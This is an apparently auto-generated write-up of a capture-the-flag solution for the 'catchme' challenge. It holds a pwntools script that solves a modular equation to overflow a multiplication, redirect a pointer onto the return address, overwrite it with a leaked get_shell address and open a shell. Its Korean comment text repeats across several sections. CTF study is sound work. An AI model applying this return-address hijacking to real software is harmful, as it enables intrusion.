# catchme exploit

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-0F041C5383BAB5CB`
> Repository: layer7-kr/SSD-CTF-2025-Challenges
> Original path: PWN/catchme/exploit/catchme_exploit.py
> Source: https://github.com/layer7-kr/SSD-CTF-2025-Challenges/blob/3efa3324bccffbbee1931429cf17e8f29063f47c/PWN/catchme/exploit/catchme_exploit.py
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** SSD CTF 2025 Challenges
**Difficulty:** 

## Description

context 설정 바이너리 로드 elf = ELF('./catchme') p = remote('localhost', 15252) get_shell 주소 읽기 void *p 의 위치를 ret address로 옮겨 get_shell 주소로 덮어야 한다. p = buf + (a*n) 에서 a*n을 overflow 시키는 것이 핵심 n 구하기: a * n ≡ 0x58 mod 2^32 → n ≡ 0x58 * a⁻¹ mod 2^32 문제에서 a는 항상 홀수이므로 a⁻¹는 항상 존재한다. n 입력

## Concept

context 설정 바이너리 로드 elf = ELF('./catchme') p = remote('localhost', 15252) get_shell 주소 읽기 void *p 의 위치를 ret address로 옮겨 get_shell 주소로 덮어야 한다. p = buf + (a*n) 에서 a*n을 overflow 시키는 것이 핵심 n 구하기: a * n ≡ 0x58 mod 2^32 → n ≡ 0x58 * a⁻¹ mod 2^32 문제에서 a는 항상 홀수이므로 a⁻¹는 항상 존재한다. n 입력

## Objective

Use the documented catchme exploit script when the same challenge pattern appears.

## Validation Notes

Script was parsed but not executed. Dynamic validation requires an authorized challenge environment.

## Indicators

- catchme exploit
- binary_exploitation

## Tools

pwntools

## Phases

### analysis: Review the documented script

context 설정 바이너리 로드 elf = ELF('./catchme') p = remote('localhost', 15252) get_shell 주소 읽기 void *p 의 위치를 ret address로 옮겨 get_shell 주소로 덮어야 한다. p = buf + (a*n) 에서 a*n을 overflow 시키는 것이 핵심 n 구하기: a * n ≡ 0x58 mod 2^32 → n ≡ 0x58 * a⁻¹ mod 2^32 문제에서 a는 항상 홀수이므로 a⁻¹는 항상 존재한다. n 입력

**Expected:** The script's inputs and assumptions match the target.

### exploitation: catchme exploit

Run the documented catchme exploit script with challenge-specific values.

```python
from pwn import *

# context 설정
context.arch = 'amd64'

# 바이너리 로드
# elf = ELF('./catchme')
p = process('./catchme')
# p = remote('localhost', 15252)

# get_shell 주소 읽기
get_shell_line = p.recvline()
get_shell_addr = int(get_shell_line.strip().split(b' = ')[1], 16)
log.success(f"get_shell addr = {hex(get_shell_addr)}")

offset_to_ret = 0x58 # stack 크기 0x50 + ret offset = 0x58
M = 2**32 # unsigned int의 최대값

# void *p 의 위치를 ret address로 옮겨 get_shell 주소로 덮어야 한다.
# p = buf + (a*n) 에서 a*n을 overflow 시키는 것이 핵심
# n 구하기: a * n ≡ 0x58 mod 2^32 → n ≡ 0x58 * a⁻¹ mod 2^32
# 문제에서 a는 항상 홀수이므로 a⁻¹는 항상 존재한다.
get_a_line = p.recvline()
get_a_val = int(get_a_line.strip().split(b' = ')[1])
log.success(f"get_a_val = {get_a_val}")
inv_a = pow(get_a_val, -1, M)
n = (offset_to_ret * inv_a) % M # 3681400552
log.info(f"calculated n = {n}")

# n 입력
p.sendlineafter(b"input n: ", str(n).encode())

# get_shell 주소를 리틀엔디안으로 입력
payload = p64(get_shell_addr)
p.sendafter(b"input 8 bytes: ", payload)

# 인터랙티브 쉘
p.interactive()
```

**Expected:** The script produces the documented output or exploit result.

## Source

- Repository: `layer7-kr/SSD-CTF-2025-Challenges`
- Path: `PWN/catchme/exploit/catchme_exploit.py`
- Commit: `3efa3324bccffbbee1931429cf17e8f29063f47c`
- URL: https://github.com/layer7-kr/SSD-CTF-2025-Challenges/blob/3efa3324bccffbbee1931429cf17e8f29063f47c/PWN/catchme/exploit/catchme_exploit.py

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
